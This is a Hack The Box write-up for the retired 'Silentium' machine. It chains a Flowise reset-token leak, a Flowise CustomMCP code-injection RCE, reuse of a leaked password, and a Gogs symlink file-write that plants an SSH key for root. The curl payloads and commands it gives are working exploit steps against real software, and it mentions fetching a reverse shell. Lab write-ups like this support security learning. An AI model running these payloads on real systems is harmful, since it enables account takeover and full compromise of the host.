# Silentium — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Easy · Retired 12 Sep 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's Silentium walkthrough](https://0xdf.gitlab.io/2026/09/12/htb-silentium.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

A staging subdomain runs Flowise, a visual AI-agent builder. An unauthenticated forgot-password endpoint returns the reset token straight in the API response (CVE-2025-58434), giving account takeover. A `CustomMCP` node then passes user config to the JavaScript `Function` constructor (CVE-2025-59528), giving code execution as root inside a Docker container. The container's environment leaks a password reused for SSH on the host. For root, an internal Gogs instance runs as root and mishandles symlinks in its file-write API (CVE-2025-8110), letting me drop an `authorized_keys` into root's home.

| Stage | Technique |
|---|---|
| Access | Flowise account takeover (CVE-2025-58434) |
| Foothold | Flowise `CustomMCP` RCE (CVE-2025-59528) → root in container |
| User | Reused `SMTP_PASSWORD` → SSH as `ben` |
| Root | Gogs symlink file-write (CVE-2025-8110) → key into `/root/.ssh` |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

SSH (22) and HTTP (80) redirecting to `silentium.htb`. Subdomain fuzzing finds `staging.silentium.htb`, which runs **Flowise 3.0.5** (`/api/v1/version`). The login page has a "Forgot password?" form.

## Access — Flowise account takeover (CVE-2025-58434)

The forgot-password response differs for real vs fake users (user enumeration), and for a real user (`ben@silentium.htb`) the full User object comes back — including a valid `tempToken`. Submit that token on the reset form to set a new password and log in as `ben`. This is CVE-2025-58434: Flowise ≤ 3.0.5 returns reset tokens in the API response.

## Foothold — CustomMCP RCE (CVE-2025-59528)

Flowise's `CustomMCP` node passes `mcpServerConfig` to the `Function()` constructor without validation, so arbitrary JavaScript runs in the Node.js process. Using `ben`'s API key:

```bash
curl -X POST http://staging.silentium.htb/api/v1/node-load-method/customMCP \
  -H "Content-Type: application/json" -H "Authorization: Bearer <ben-api-key>" \
  -d '{"loadMethod":"listActions","inputs":{"mcpServerConfig":"({x:(function(){process.mainModule.require(\"child_process\").execSync(\"ping -c 1 10.10.x.x\");return 1;})()})"}}'
```

`ping` confirms RCE. Bash isn't present (it's an Alpine image), so upload a Python reverse shell with `wget` and run it with `python`. That lands a shell as **root inside the container**.

## User — reused password

The container is Docker (`.dockerenv`, hostname is random hex). Its environment holds two passwords: `FLOWISE_PASSWORD` (already changed during the takeover) and `SMTP_PASSWORD`. The SMTP one is reused for the host account `ben`:

```bash
ssh ben@silentium.htb   # SMTP_PASSWORD value
```

`user.txt` is in `ben`'s home.

## Root — Gogs symlink file-write (CVE-2025-8110)

`/opt/gogs/gogs/gogs web` runs as **root**. Tunnel to its port (3000/3001) over SSH and register an account. CVE-2025-8110 abuses Gogs' handling of symlinks in the repository file API: create a repo, commit a symlink pointing at `/root/.ssh`, then use the contents PUT API to write `authorized_keys` through that symlink:

```bash
ln -s /root/.ssh sshdir && git add sshdir && git commit -m x && git push
curl -X PUT http://localhost:3001/api/v1/repos/<user>/<repo>/contents/sshdir/authorized_keys \
  -H 'Authorization: token <PAT>' -H 'Content-Type: application/json' \
  --data '{"message":"x","content":"<base64 public key>"}'
```

The API errors after writing, but the file lands. SSH in as root for `root.txt`.

## How to fix it

- Upgrade Flowise to 3.0.6+ (fixes both the token leak and the CustomMCP RCE) and never return reset tokens or account objects in API responses.
- Don't put secrets in container environment variables, and never reuse a service password for a shell account.
- Upgrade Gogs past the CVE-2025-8110 fix, don't run it as root, and canonicalise paths to reject symlinks in the file API.
